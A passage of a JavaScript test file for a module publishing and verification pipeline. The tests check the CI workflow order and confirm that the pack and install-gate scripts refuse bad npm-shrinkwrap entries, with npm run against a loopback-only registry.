  const at = (pattern) => verifySteps.findIndex((step) => pattern.test(step));
  const checkout = at(/uses: actions\/checkout@[0-9a-f]{40} # v4\.4\.0/);
  const download = at(/uses: actions\/download-artifact@[0-9a-f]{40} # v4\.3\.0[\s\S]*name: tested[\s\S]*path: \$\{\{ runner\.temp \}\}\/tested$/m);
  const judge = at(/run: scripts\/verify-module\.sh "\$FOLDER" "tested\/\$\{FOLDER#modules\/\}\.tgz" --sha512-to "\$GITHUB_OUTPUT"$/m);
  const upload = at(/uses: actions\/upload-artifact@[0-9a-f]{40} # v4\.6\.2[\s\S]*name: checked/);
  assert.ok(checkout === 0 && download > checkout && judge > download && upload > judge, `checkout, download, verify, upload: ${checkout}, ${download}, ${judge}, ${upload}`);
  assert.match(verifySteps[judge], /id: verify/);
  // Verify takes no value from the test job but the file: it works out the module itself, and no job reads another job's outputs but verify's.
  const module = at(/id: module[\s\S]*folder="modules\/\$\{GITHUB_REF_NAME%-v\*\}"/);
  assert.ok(module > checkout && module < judge, `the verify job works out the module before it judges: ${module}`);
  assert.match(verify, /folder: \$\{\{ steps\.module\.outputs\.folder \}\}/);
  assert.match(verifySteps[judge], /FOLDER: \$\{\{ steps\.module\.outputs\.folder \}\}/);
  assert.ok(!/needs\.test\.outputs|outputs\.folder[\s\S]*needs\.test/.test(workflow) && !/\n    outputs:/.test(testJob), 'the test job hands on no output, and nothing reads one');
  assert.match(verify, /gate_sha512: \$\{\{ steps\.verify\.outputs\.sha512 \}\}/);

  // The texts say what the code does: everything but the files under dist/ is tied to the commit, and code run in the test job can shape those.
  assert.match(workflow, /What the verify job cannot judge: the files under dist\/\.[\s\S]*can\n# shape those files\. Everything else in the file is tied to the commit\./);
  assert.match(fs.readFileSync(path.join(target, 'CONTRIBUTING.md'), 'utf8'), /can shape the files under `dist\/`; the verify job ties everything else in the file to the commit, and does not judge those files/);

  assert.match(publish, /needs: verify\n/);
  assert.match(publish, /name: checked/);
  assert.match(publish, /FOLDER: \$\{\{ needs\.verify\.outputs\.folder \}\}/);
  assert.match(publish, /GATE_SHA512: \$\{\{ needs\.verify\.outputs\.gate_sha512 \}\}/);

  // verify-module.sh: the list from the committed lock, held to the file's; the entries and hosts; the pack check; then the install check.
  const verifyScript = codeOf(fs.readFileSync(path.join(target, 'scripts/verify-module.sh'), 'utf8'));
  const steps = [/node_modules/, /make-shrinkwrap\.mjs" "\$folder" --lock "\$root\/pnpm-lock\.yaml"/, /judge-packed\.mjs" "\$folder" "\$tested" --list "\$folder\/npm-shrinkwrap\.json"/, /pack-module\.mjs" "\$folder" "\$scratch\/pack-check" --packed/, /install-matches-shrinkwrap\.mjs" "\$kept"/, />"\$record"$/m].map((pattern) => verifyScript.search(pattern));
  assert.ok(steps.every((place, index) => place >= 0 && (index === 0 || place > steps[index - 1])), `refuse an install, make the list, judge the whole file, pack check, install check, record, in that order; found ${steps}`);
  assert.ok(!/\b(corepack|npx)\b|\bpnpm\s|^\s*npm\s|\$\(npm\s/m.test(verifyScript), 'verify-module.sh runs no package manager itself');
  // The check installs from the frozen lock, runs the tests, makes the list from that same lock, packs; no step has npm make the list.
  const checkScript = fs.readFileSync(path.join(target, 'scripts/check-module.sh'), 'utf8');
  const order = [/pnpm install --frozen-lockfile/, /corepack pnpm test /, /make-shrinkwrap\.mjs" "\$folder" --lock "\$root\/pnpm-lock\.yaml"/, /pack-module\.mjs/].map((pattern) => checkScript.search(pattern));
  assert.ok(order.every((place, index) => place >= 0 && (index === 0 || place > order[index - 1])), `install, tests, list, pack in that order; found them at ${order}`);
  assert.ok(!/make-shrinkwrap\.mjs(?:[^\n]|\\\n)*--npm/.test(checkScript), 'the check never has npm make the list');
  assert.ok(!/LF_OFFLINE_PROOF/.test(checkScript.slice(checkScript.indexOf('make-shrinkwrap') - 200, checkScript.indexOf('make-shrinkwrap') + 200)), 'the list is made the same way offline and in a release');
  assert.ok(!/make-shrinkwrap\.mjs(?:[^\n]|\\\n)*--npm/.test(workflow), 'the workflow never has npm make the list');
  assert.ok(fs.existsSync(path.join(target, 'scripts/install-matches-shrinkwrap.mjs')), 'the written repository carries the compare script the workflow calls');
});

// pack-module.mjs on a process module: `corepack pnpm pack` is a stand in that tars the folder the test names (PACK_FROM/package).
function packRoot({ shrinkwrap, manifest = {}, files = {}, audit = {}, rootPackage } = {}) {
  const root = fs.realpathSync(scratch());
  if (rootPackage !== undefined) put(root, 'package.json', JSON.stringify(rootPackage));
  for (const file of ['pack-module.mjs', 'audit-overrides.mjs', 'closure-overrides.mjs', 'load-semver.mjs', 'make-shrinkwrap.mjs', 'install-matches-shrinkwrap.mjs']) put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
  fs.mkdirSync(path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules'), { recursive: true });
  fs.symlinkSync(path.dirname(createRequire(import.meta.url).resolve('semver/package.json', { paths: [path.resolve(here, '../..'), path.resolve(here, '../../node_modules/.pnpm/node_modules')] })), path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules/semver'));
  const pkg = { ...SHRINK_MANIFEST, devDependencies: undefined, main: 'dist/index.js', types: 'dist/index.d.ts', bin: { 'lf-procy': './dist/serve.js' }, ...manifest };
  put(root, 'modules/procy/package.json', JSON.stringify(pkg));
  put(root, 'modules/procy/lf-external.yaml', PROCESS_ENTRY_YAML);
  put(root, 'pack/package/package.json', JSON.stringify(pkg));
  put(root, 'pack/package/lf-external.yaml', PROCESS_ENTRY_YAML);
  put(root, 'pack/package/dist/index.js', "require('aws');\n");
  put(root, 'pack/package/dist/serve.js', '\n');
  put(root, 'pack/package/dist/index.d.ts', '\n');
  for (const [file, content] of Object.entries(files)) put(root, `pack/package/${file}`, content);
  if (shrinkwrap !== undefined) put(root, 'pack/package/npm-shrinkwrap.json', JSON.stringify(shrinkwrap));
  if (audit !== null) put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides: audit }));
  put(root, 'bin/corepack', `#!/bin/sh\ndest=""\nwhile [ $# -gt 0 ]; do [ "$1" = "--pack-destination" ] && dest="$2"; shift; done\nnode "${path.join(here, 'fixtures/npm-form-tar.mjs')}" "$dest/procy-0.12.8.tgz" "$PACK_FROM" package\n`);
  fs.chmodSync(path.join(root, 'bin/corepack'), 0o755);
  return root;
}
const packModule = (root) => spawnSync(process.execPath, [path.join(root, 'scripts/pack-module.mjs'), path.join(root, 'modules/procy'), path.join(root, 'out')], { cwd: root, encoding: 'utf8', env: { ...process.env, PACK_FROM: path.join(root, 'pack'), PATH: `${path.join(root, 'bin')}:${process.env.PATH}` } });
const goodShrinkwrap = () => structuredClone(shrinkOf().shrinkwrap);

test('pack: a process module\'s tarball holds npm-shrinkwrap.json, and a shrinkwrap that is fit to publish passes', () => {
  const packed = packModule(packRoot({ shrinkwrap: goodShrinkwrap() }));
  assert.equal(packed.status, 0, packed.stderr);
  assert.match(packed.stdout.trim(), /out\/procy-0\.12\.8\.tgz$/);
});

test('pack: a process module\'s tarball with no npm-shrinkwrap.json is refused, naming the file and what makes it', () => {
  const packed = packModule(packRoot({}));
  assert.equal(packed.status, 1);
  assert.match(packed.stderr, /the tarball holds no npm-shrinkwrap\.json: make it with scripts\/make-shrinkwrap\.mjs --lock <pnpm-lock\.yaml> before packing, and name it in "files" of package\.json/);
});

test('pack: a shrinkwrap that lists a package with no integrity value is refused, naming the package', () => {
  const shrinkwrap = goodShrinkwrap();
  delete shrinkwrap.packages['node_modules/aws'].integrity;
  const packed = packModule(packRoot({ shrinkwrap }));
  assert.equal(packed.status, 1);
  assert.match(packed.stderr, /npm-shrinkwrap\.json: aws 1\.0\.0 \(node_modules\/aws\) has no integrity value/);
});

test('pack: a shrinkwrap that disagrees with the package file\'s declared dependencies is refused', () => {
  const shrinkwrap = goodShrinkwrap();
  shrinkwrap.packages[''].dependencies.aws = '1.0.1';
  const packed = packModule(packRoot({ shrinkwrap }));
  assert.equal(packed.status, 1);
  assert.match(packed.stderr, /root entry's dependencies gives aws as "1\.0\.1" and package\.json declares "1\.0\.0"/);
  const moved = goodShrinkwrap();
  moved.packages['node_modules/aws'].version = '2.0.0';
  assert.match(packModule(packRoot({ shrinkwrap: moved })).stderr, /package\.json declares aws "1\.0\.0", and the shrinkwrap places aws 2\.0\.0/);
});

test('pack: a shrinkwrap that still lists a development package, or a dependency from git, is refused by name', () => {
  const dev = goodShrinkwrap();
  dev.packages['node_modules/peer'].dev = true;
  assert.match(packModule(packRoot({ shrinkwrap: dev })).stderr, /peer 1\.0\.0 \(node_modules\/peer\) is a development package/);
  const git = goodShrinkwrap();
  git.packages['node_modules/aws'].resolved = 'git+https://github.com/x/aws.git#abc123';
  const packed = packModule(packRoot({ shrinkwrap: git }));
  assert.equal(packed.status, 1);
  assert.match(packed.stderr, /aws 1\.0\.0 \(node_modules\/aws\) comes from git\+https:\/\/github\.com\/x\/aws\.git#abc123, not from https:\/\/registry\.npmjs\.org\//);
});

test('pack: a shrinkwrap that carries a package the engine\'s audit overrides forbid is refused by name; one that carries the patched version passes', () => {
  const audit = { 'shared@>=1.0.0 <1.5.0': '^1.5.0' };
  const bad = packModule(packRoot({ shrinkwrap: goodShrinkwrap(), audit }));
  assert.equal(bad.status, 1);
  assert.match(bad.stderr, /npm-shrinkwrap\.json: shared 1\.0\.0 is installed, and the audit override "shared@>=1\.0\.0 <1\.5\.0": "\^1\.5\.0" names it; the shrinkwrap lists it/);
  const patched = goodShrinkwrap();
  patched.packages['node_modules/shared'].version = '1.5.1';
  patched.packages['node_modules/shared'].resolved = 'https://registry.npmjs.org/shared/-/shared-1.5.1.tgz';
  patched.packages['node_modules/@listen-fire/module-runtime'].dependencies.shared = '1.5.1';
  patched.packages['node_modules/aws/node_modules/shared'].version = '2.0.0';
  assert.equal(packModule(packRoot({ shrinkwrap: patched, audit })).status, 0);
});

test('pack: a process module in a repository with no audit-overrides.json is refused by name, not packed unchecked', () => {
  const packed = packModule(packRoot({ shrinkwrap: goodShrinkwrap(), audit: null }));
  assert.equal(packed.status, 1);
  assert.match(packed.stderr, /the repository holds no audit-overrides\.json at .*audit-overrides\.json, so the list cannot be checked against the engine's audit overrides/);
});

test('pack: a module with an lf block (an adapter) is not asked for a shrinkwrap', () => {
  const root = packRoot({ manifest: { lf: { name: '@lf/procy', component: 'dist/procy.wasm' }, main: 'dist/index.js', bin: undefined }, files: { 'dist/procy.wasm': 'wasm' } });
  const packed = packModule(root);
  assert.equal(packed.status, 0, packed.stderr);
});

// ---- npm makes the list, and an install of the tarball is compared with it, against a registry on this machine's loopback ----

// A registry of the packages a test adds, on loopback: each package's record and tarball, and `_hasShrinkwrap` for a version whose tarball holds
// npm-shrinkwrap.json, as the npm registry writes it. Nothing else answers, so no request leaves the machine.
async function loopbackRegistry() {
  const records = new Map();
  const files = new Map();
  const folder = fs.realpathSync(scratch());
  const server = http.createServer((request, response) => {
    const asked = decodeURIComponent(request.url.split('?')[0]).replace(/^\//, '');
    const base = `http://127.0.0.1:${server.address().port}/`;
    if (files.has(asked)) {
      response.writeHead(200, { 'content-type': 'application/octet-stream' });
      return response.end(fs.readFileSync(files.get(asked)));
    }
    const record = records.get(asked);
    if (record === undefined) {
      response.writeHead(404, { 'content-type': 'application/json' });
      return response.end('{"error":"not found"}');
    }
    response.writeHead(200, { 'content-type': 'application/json' });
    response.end(JSON.stringify(record).replaceAll('BASE/', base));
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const url = `http://127.0.0.1:${server.address().port}/`;
  const pack = (manifest, extra = {}) => {
    const dir = fs.mkdtempSync(path.join(folder, 'pkg-'));
    put(dir, 'package/package.json', JSON.stringify(manifest));
    put(dir, 'package/index.js', 'module.exports = 1;\n');
    // The process module of these tests carries the install entry a start of it checks.
    if (manifest.name === MOD.name) put(dir, 'package/lf-external.yaml', MOD_ENTRY);
    for (const [file, content] of Object.entries(extra)) put(dir, `package/${file}`, content);
    const tarball = path.join(dir, `${manifest.name.replace('/', '-')}-${manifest.version}.tgz`);
    // The form npm and pnpm pack write: the reader refuses any other header (bsdtar's, for one).
    fs.writeFileSync(tarball, rawTarball(entriesOfFolder(dir, 'package')));
    return tarball;
  };
  const add = (manifest, extra = {}) => {
    const tarball = pack(manifest, extra);
    const file = `${manifest.name}/-/${manifest.name.split('/').pop()}-${manifest.version}.tgz`;
    files.set(file, tarball);
    const record = records.get(manifest.name) ?? { name: manifest.name, 'dist-tags': {}, versions: {} };
    const integrity = `sha512-${crypto.createHash('sha512').update(fs.readFileSync(tarball)).digest('base64')}`;
    record.versions[manifest.version] = { ...manifest, ...('npm-shrinkwrap.json' in extra ? { _hasShrinkwrap: true } : {}), dist: { tarball: `BASE/${file}`, integrity } };
    record['dist-tags'].latest = manifest.version;
    records.set(manifest.name, record);
    return tarball;
  };
  return { url, add, pack, close: () => new Promise((resolve) => server.close(resolve)) };
}

// A child process the loopback registry in this process can answer while it runs.
const runAsync = (command, args, options = {}) =>
  new Promise((resolve) => {
    const child = spawn(command, args, { ...options, stdio: ['ignore', 'pipe', 'pipe'] });
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (chunk) => (stdout += chunk));
    child.stderr.on('data', (chunk) => (stderr += chunk));
    const timer = setTimeout(() => child.kill('SIGTERM'), 120000);
    child.on('close', (status) => {
      clearTimeout(timer);
      resolve({ status, stdout, stderr });
    });
  });

// leaf 1.0.0 is the version an audit override forbids; dep-a asks for it exactly, peer-p is a peer, opt-o an optional dependency.
const FIXTURE_PACKAGES = [
  { name: 'leaf', version: '1.0.0' },
  { name: 'leaf', version: '1.0.5' },
  { name: 'dep-a', version: '1.0.0', dependencies: { leaf: '1.0.0' } },
  { name: 'tidy', version: '1.0.0' },
  { name: 'peer-p', version: '1.0.0', dependencies: { tidy: '^1.0.0' } },
  { name: 'opt-o', version: '1.0.0' },
];
const MOD = { name: '@listen-fire/mod', version: '1.0.0', main: 'index.js', dependencies: { 'dep-a': '^1.0.0' }, optionalDependencies: { 'opt-o': '^1.0.0' }, devDependencies: { jest: '29.7.0' }, engines: { node: '>=24' }, lfNode: { reaches: ['api.example.com'] } };
const MOD_ENTRY = 'name: mod\nkind: core\nslot: ocr\ncommand: [node, node_modules/@listen-fire/mod/index.js]\n';
const WITH_PEER = { ...MOD, peerDependencies: { 'peer-p': '^1.0.0' } };

// A written repository with the module at modules/mod, the scripts that make and check its list, and its audit overrides.
function npmListRoot(manifest, overrides = { 'leaf@<1.0.5': '^1.0.5' }) {
  const root = fs.realpathSync(scratch());
  for (const file of ['make-shrinkwrap.mjs', 'load-semver.mjs', 'audit-overrides.mjs', 'closure-overrides.mjs', 'install-matches-shrinkwrap.mjs']) put(root, `scripts/${file}`, fs.readFileSync(path.join(here, file), 'utf8'));
  fs.mkdirSync(path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules'), { recursive: true });
  fs.symlinkSync(path.dirname(createRequire(import.meta.url).resolve('semver/package.json', { paths: [path.resolve(here, '../..'), path.resolve(here, '../../node_modules/.pnpm/node_modules')] })), path.join(root, 'node_modules/.pnpm/semver@7.9.9/node_modules/semver'));
  put(root, 'modules/mod/package.json', JSON.stringify(manifest));
  put(root, 'audit-overrides.json', JSON.stringify({ takenFrom: 'a commit', overrides }));
  return root;
}
// Every npm command a test runs names a registry on this machine's loopback, and nothing else.
const loopbackOnly = (registry) => assert.match(registry, /^http:\/\/127\.0\.0\.1:\d+\/$/, `a test names only a loopback registry; found ${registry}`);
const makeList = (root, registry, env = {}) => loopbackOnly(registry) ?? runAsync(process.execPath, [path.join(root, 'scripts/make-shrinkwrap.mjs'), path.join(root, 'modules/mod'), '--npm', '--registry', registry], { cwd: root, env: { ...process.env, LF_OFFLINE_PROOF: '', ...env } });
const compareTarball = (root, tarball, registry) => loopbackOnly(registry) ?? runAsync(process.execPath, [path.join(root, 'scripts/install-matches-shrinkwrap.mjs'), tarball, '--registry', registry], { cwd: root, env: process.env });

// The list and the staging lock listen-fire derives from it, as files: a test of listen-fire itself can feed it the same list and compare.
const STAGING_FIXTURE = path.join(here, 'fixtures/staging-lock');
const fixtureFile = (file) => JSON.parse(fs.readFileSync(path.join(STAGING_FIXTURE, file), 'utf8'));
const realSri = (text) => `sha512-${crypto.createHash('sha512').update(text).digest('base64')}`;

test('gate: the staging folder is the one listen-fire writes: a package.json naming the packed file, and a lock of the list laid beside the module, with the module entered by the sha512 of the file', () => {
  const manifest = fixtureFile('module-package.json');
  const pin = fixtureFile('pin.json');
  const tree = pinnedTree({ shrinkwrap: fixtureFile('npm-shrinkwrap.json'), manifest, registry: pin.registry });
  assert.equal(packFileName(manifest), pin.file);
  const { packageJson, lock } = stagingFiles({ manifest, file: pin.file, integrity: pin.integrity, tree });
  assert.deepEqual(packageJson, fixtureFile('staging-package.json'));
  assert.deepEqual(lock, fixtureFile('staging-package-lock.json'));
  assert.deepEqual(Object.keys(lock.packages), ['', 'node_modules/@listen-fire/mod', ...Object.keys(fixtureFile('npm-shrinkwrap.json').packages).slice(1)]);
  assert.equal(tree.packages.get('node_modules/opt-o').mayBeAbsent, true);
  assert.equal(tree.packages.get('node_modules/peer-p').mayBeAbsent, false, 'a peer is installed, so it must be');
});

test('gate: before npm runs, a list that leaves a need to npm\'s choice, or holds an entry listen-fire refuses, is refused by name', () => {
  const manifest = fixtureFile('module-package.json');
  const registry = fixtureFile('pin.json').registry;
  const refused = (change, pattern) => {
    const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
    change(shrinkwrap.packages);
    assert.throws(() => pinnedTree({ shrinkwrap, manifest, registry }), (error) => error instanceof PinRefusal && pattern.test(error.message), `expected ${pattern}`);
  };
  refused((p) => delete p['node_modules/dep-a/node_modules/leaf'] && delete p['node_modules/leaf'], /npm-shrinkwrap\.json pins no leaf, which dep-a depends on, so npm would choose its version by range/);
  refused((p) => delete p['node_modules/peer-p'], /pins no peer-p, which @listen-fire\/mod depends on as a peer/);
  refused((p) => delete p['node_modules/tidy'], /pins no tidy, which peer-p depends on,/);
  refused((p) => (p['node_modules/leaf'].link = true), /lists leaf@1\.0\.5 at node_modules\/leaf as a link/);
  refused((p) => delete p['node_modules/leaf'].integrity, /lists leaf@1\.0\.5 with no integrity value/);
  refused((p) => (p['node_modules/leaf'].integrity = SRI('a')), /which is not one sha512 value/);
  refused((p) => (p['node_modules/leaf'].resolved = 'https://127.0.0.2:4873/leaf/-/leaf-1.0.5.tgz'), /from https:\/\/127\.0\.0\.2:4873\/leaf.*which is not an address on the registry @listen-fire\/mod is installed from \(https:\/\/127\.0\.0\.1:4873\)/);
  refused((p) => (p['../outside'] = p['node_modules/leaf']), /places a package at \.\.\/outside, which is not a place in node_modules/);
  refused((p) => (p['node_modules/@listen-fire/mod'] = p['node_modules/leaf']), /lists @listen-fire\/mod itself/);
  assert.throws(() => pinnedTree({ shrinkwrap: fixtureFile('npm-shrinkwrap.json'), manifest, registry: 'http://127.0.0.2:4873/' }), /Expected the registry to be an https address \(or http on 127\.0\.0\.1, for a test\)/);
  // As listen-fire add at f63fae2122 refuses them (pinned_tree, every_dependency_from_the_registry).
  refused((p) => (p['node_modules/leaf'].version = '1.0'), /lists leaf@1\.0 at node_modules\/leaf, and its "version" is not a version/);
  refused((p) => (p['node_modules/leaf'].version = 'v1.0.5'), /its "version" is not a version/);
  refused((p) => (p['node_modules/leaf'].link = 1), /lists leaf@1\.0\.5 at node_modules\/leaf as a link/);
  refused((p) => (p['node_modules/leaf'].inBundle = true), /lists leaf@1\.0\.5 at node_modules\/leaf as bundled inside another package, which npm takes from that package's file, not from the registry/);
  // npm unpacks an entry marked hasShrinkwrap first and reads that package's own list, whose packages this list does not pin.
  const own = (at, mark, value) => (p) => (p[at][mark] = value);
  refused(own('node_modules/leaf', 'hasShrinkwrap', true), /lists leaf@1\.0\.5 at node_modules\/leaf as carrying hasShrinkwrap, so npm would read that package's own list of packages, which this list does not pin/);
  refused(own('node_modules/leaf', '_hasShrinkwrap', true), /lists leaf@1\.0\.5 at node_modules\/leaf as carrying _hasShrinkwrap, so npm would read/);
  refused(own('node_modules/leaf', 'hasShrinkwrap', 1), /as carrying hasShrinkwrap/);
  refused(own('', 'hasShrinkwrap', true), /lists the module itself as carrying hasShrinkwrap, so npm would read/);
  {
    const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
    shrinkwrap.packages['node_modules/leaf'].hasShrinkwrap = false;
    shrinkwrap.packages[''].hasShrinkwrap = false;
    assert.doesNotThrow(() => pinnedTree({ shrinkwrap, manifest, registry }));
  }
  refused((p) => (p['node_modules/leaf'].name = 'other'), /lists leaf@1\.0\.5 at node_modules\/leaf under the name "other": an npm alias names another package than its place/);
  refused((p) => (p['node_modules/dep-a'].dependencies = { leaf: 'git+https://example.com/leaf.git' }), /dep-a gives "leaf" in its dependencies as "git\+https:\/\/example\.com\/leaf\.git", which is not a version or a range of a package on the registry/);
  refused((p) => (p['node_modules/dep-a'].dependencies = { leaf: 'npm:other@1.0.0' }), /dep-a gives "leaf" in its dependencies as "npm:other@1\.0\.0"/);
  refused((p) => (p['node_modules/dep-a'].dependencies = { leaf: 'leaf-1.0.5.tgz' }), /dep-a gives "leaf" in its dependencies as "leaf-1\.0\.5\.tgz"/);
  for (const range of ['https://example.com/leaf.tgz', 'file:../leaf', 'github:acme/leaf', './leaf']) {
    assert.throws(() => pinnedTree({ shrinkwrap: fixtureFile('npm-shrinkwrap.json'), manifest: { ...manifest, dependencies: { ...manifest.dependencies, 'dep-a': range } }, registry }), (error) => error instanceof PinRefusal && error.message.includes(`@listen-fire/mod gives "dep-a" in its dependencies as ${JSON.stringify(range)}, which is not a version or a range`), range);
  }
  for (const range of ['^1.0.0', '>=1.0.0 <2.0.0 || 3.x', 'latest', '*', '1.0.0-beta.1']) assert.ok(isRegistryRange(range), range);
});

test('gate: the rules listen-fire add gained at 008ed11927 before npm runs: a bundling entry, the empty range, an unpinned optional dependency or a dependency of an entry npm may leave out, each refused naming its refusal', () => {
  const manifest = fixtureFile('module-package.json');
  const registry = fixtureFile('pin.json').registry;
  const refused = (change, pattern, withManifest = manifest) => {
    const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
    change(shrinkwrap.packages);
    assert.throws(() => pinnedTree({ shrinkwrap, manifest: withManifest, registry }), (error) => error instanceof PinRefusal && pattern.test(error.message), `expected ${pattern}`);
  };
  for (const field of ['bundleDependencies', 'bundledDependencies']) refused((p) => (p['node_modules/leaf'][field] = ['x']), /lists leaf@1\.0\.5 at node_modules\/leaf as bundling packages inside its own file.*\(listen-fire refuses it as NODE_MODULE_TREE_DIFFERS\)$/);
  refused(() => {}, /@listen-fire\/mod gives "dep-a" in its dependencies as "", which is not a version or a range/, { ...manifest, dependencies: { 'dep-a': '' } });
  refused(() => {}, /gives "dep-a" in its dependencies as " "/, { ...manifest, dependencies: { 'dep-a': ' ' } });
  refused(() => {}, /pins no opt-x, which @listen-fire\/mod depends on optionally, so npm would choose its version by range \(listen-fire refuses it as NODE_MODULE_TREE_DIFFERS\)/, { ...manifest, optionalDependencies: { ...manifest.optionalDependencies, 'opt-x': '^1.0.0' } });
  refused((p) => (p['node_modules/opt-o'].dependencies = { gone: '^1.0.0' }), /pins no gone, which opt-o depends on, so npm/);
  refused((p) => (p['node_modules/opt-o'].optionalDependencies = { gone: '^1.0.0' }), /pins no gone, which opt-o depends on optionally/);
  assert.equal(isRegistryRange(''), false);
});

test('gate: four readings agree with Rust\'s: the engines range as Engines::parse and VersionReq::parse read it, a version number over 64 bits, a package.json that is not UTF-8 or holds an unpaired surrogate, and names upper cased in ASCII only', () => {
  for (const range of ['>=24,<25', '>=24.20.0 <25', '^22.12.0 || >=24', '>=24.x', '>=24.0.x', '=24.0.0-rc.1', '>=18446744073709551615']) assert.ok(isEngines(range), range);
  for (const range of ['>=v24', '>=24.0-rc', '>=24.x.1', '>=99999999999999999999', '>=18446744073709551616', '>=024', '>=24,', '>=24,, <25', '>=24.0.0-01']) assert.equal(isEngines(range), false, range);
  const manifest = fixtureFile('module-package.json');
  const registry = fixtureFile('pin.json').registry;
  const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
  shrinkwrap.packages['node_modules/leaf'].version = '18446744073709551616.0.0';
  assert.throws(() => pinnedTree({ shrinkwrap, manifest, registry }), (error) => error instanceof PinRefusal && /lists leaf@18446744073709551616\.0\.0 at node_modules\/leaf, and its "version" is not a version.*NODE_MODULE_TREE_DIFFERS/.test(error.message));
  shrinkwrap.packages['node_modules/leaf'].version = '1.0.18446744073709551615';
  assert.doesNotThrow(() => pinnedTree({ shrinkwrap, manifest, registry }), 'a number that fits in 64 bits is a version');
  const dir = fs.realpathSync(scratch());
  const gate = (body) => {
    const at = path.join(dir, `p-${crypto.randomUUID()}.tgz`);
    fs.writeFileSync(at, rawTarball([{ name: 'package/package.json', body }]));
    return spawnSync(process.execPath, [path.join(here, 'install-matches-shrinkwrap.mjs'), at, '--registry', 'http://127.0.0.1:9/'], { encoding: 'utf8' });
  };
  assert.match(gate(Buffer.concat([Buffer.from('{"name":"x","version":"1.0.0","description":"'), Buffer.from([0xff]), Buffer.from('"}')])).stderr, /could not be read: its package\.json is not a JSON object: it is not UTF-8 text.*NODE_MODULE_PACKAGE_DIFFERS/);
  assert.match(gate('{"name":"x","version":"1.0.0","description":"\\ud800"}').stderr, /could not be read: its package\.json is not a JSON object: it holds an unpaired surrogate.*NODE_MODULE_PACKAGE_DIFFERS/);
  assert.match(gate('{"name":"x","version":"1.0.0","description":"\\ud83d\\ude00"}').stderr, /holds no npm-shrinkwrap\.json|NODE_MODULE_SHRINKWRAP_MISSING/, 'a paired surrogate is text');
  for (const name of ['LF_EXıT_WITH_PARENT', 'MODULE_ſOCKET', 'noDE_x'.replace('D', 'Ꭰ')]) assert.equal(maySet(name), true, name);
  assert.equal(maySet('node_options'), false);
});

test('gate: a packed file is read only up to the size limit before it is unpacked, as listen-fire reads the file npm fetched (read_package_file at 008ed11927); a package.json that is not a JSON object is refused by name', () => {
  const file = path.join(fs.realpathSync(scratch()), 'small.tgz');
  const bytes = rawTarball([{ name: 'package/package.json', body: '{"name":"x","version":"1.0.0"}' }]);
  fs.writeFileSync(file, bytes);
  const gate = (env, at = file) => spawnSync(process.execPath, [path.join(here, 'install-matches-shrinkwrap.mjs'), at, '--registry', 'http://127.0.0.1:9/'], { encoding: 'utf8', env: { ...process.env, ...env } });
  const limited = gate({ LF_NODE_PACKAGE_MAX_BYTES: String(bytes.length - 1) });
  assert.equal(limited.status, 1, limited.stderr);
  assert.match(limited.stderr, new RegExp(`is more than ${bytes.length - 1} bytes, the most listen-fire reads of a package file \\(LF_NODE_PACKAGE_MAX_BYTES\\).*\\(listen-fire refuses it as NODE_MODULE_PACKAGE_DIFFERS\\)`));
  const listed = path.join(path.dirname(file), 'array.tgz');
  fs.writeFileSync(listed, rawTarball([{ name: 'package/package.json', body: '[1]' }]));
  assert.match(gate({}, listed).stderr, /could not be read: its package\.json is not a JSON object.*NODE_MODULE_PACKAGE_DIFFERS/);
  const mark = '\ufeff';
  const bommed = (name, files) => {
    const at = path.join(path.dirname(file), name);
    fs.writeFileSync(at, rawTarball(files));
    return gate({}, at).stderr;
  };
  assert.match(bommed('bom-manifest.tgz', [{ name: 'package/package.json', body: `${mark}{"name":"x","version":"1.0.0"}` }]), /could not be read: its package\.json is not a JSON object: it starts with a byte order mark.*NODE_MODULE_PACKAGE_DIFFERS/);
  assert.match(bommed('bom-list.tgz', [{ name: 'package/package.json', body: '{"name":"x","version":"1.0.0"}' }, { name: 'package/npm-shrinkwrap.json', body: `${mark}{"packages":{}}` }]), /could not be read: its npm-shrinkwrap\.json is not a JSON object: it starts with a byte order mark.*NODE_MODULE_PACKAGE_DIFFERS/);
});

test('gate: the facts printed for the modules list are counted from the module\'s own shrinkwrap, the same on every machine: every entry under packages, the root (the module) included, an optional one for another system included, and the entries that declare install scripts', () => {
  const shrinkwrap = fixtureFile('npm-shrinkwrap.json');
  const manifest = { name: '@listen-fire/mod', version: '1.0.0' };
  shrinkwrap.packages['node_modules/fsevents'] = { version: '2.3.3', resolved: 'https://127.0.0.1:4873/fsevents/-/fsevents-2.3.3.tgz', integrity: SRI('f'), optional: true, os: ['darwin'], hasInstallScript: true };
  shrinkwrap.packages['node_modules/leaf'].hasInstallScript = true;
  assert.ok(Object.hasOwn(shrinkwrap.packages, ''), 'the fixture lists the module itself as the root');
  const pinned = Object.keys(shrinkwrap.packages).length;
  assert.deepEqual(listedCounts(shrinkwrap, manifest), { packages: pinned, installScripts: ['fsevents@2.3.3', 'leaf@1.0.5'] });
  const withoutOptional = structuredClone(shrinkwrap);
  delete withoutOptional.packages['node_modules/fsevents'];
  assert.equal(listedCounts(withoutOptional, manifest).packages, pinned - 1, 'an optional package for another system counts, though npm does not place it here');
  const rooted = structuredClone(shrinkwrap);
  rooted.packages[''].hasInstallScript = true;
  assert.deepEqual(listedCounts(rooted, manifest).installScripts, ['@listen-fire/mod@1.0.0', 'fsevents@2.3.3', 'leaf@1.0.5'], 'the root is an entry too: its own install script is listed under the module\'s name');
  const withDev = structuredClone(shrinkwrap);
  withDev.packages['node_modules/tooling'] = { version: '1.0.0', resolved: 'https://127.0.0.1:4873/tooling/-/tooling-1.0.0.tgz', integrity: SRI('t'), dev: true, hasInstallScript: true };
  withDev.packages['node_modules/maybe'] = { version: '1.0.0', resolved: 'https://127.0.0.1:4873/maybe/-/maybe-1.0.0.tgz', integrity: SRI('m'), devOptional: true };
  assert.deepEqual(listedCounts(withDev, manifest), { packages: pinned + 1, installScripts: ['fsevents@2.3.3', 'leaf@1.0.5'] }, 'only an entry marked dev: true is left out: npm never places one for an install');
  const twice = structuredClone(shrinkwrap);
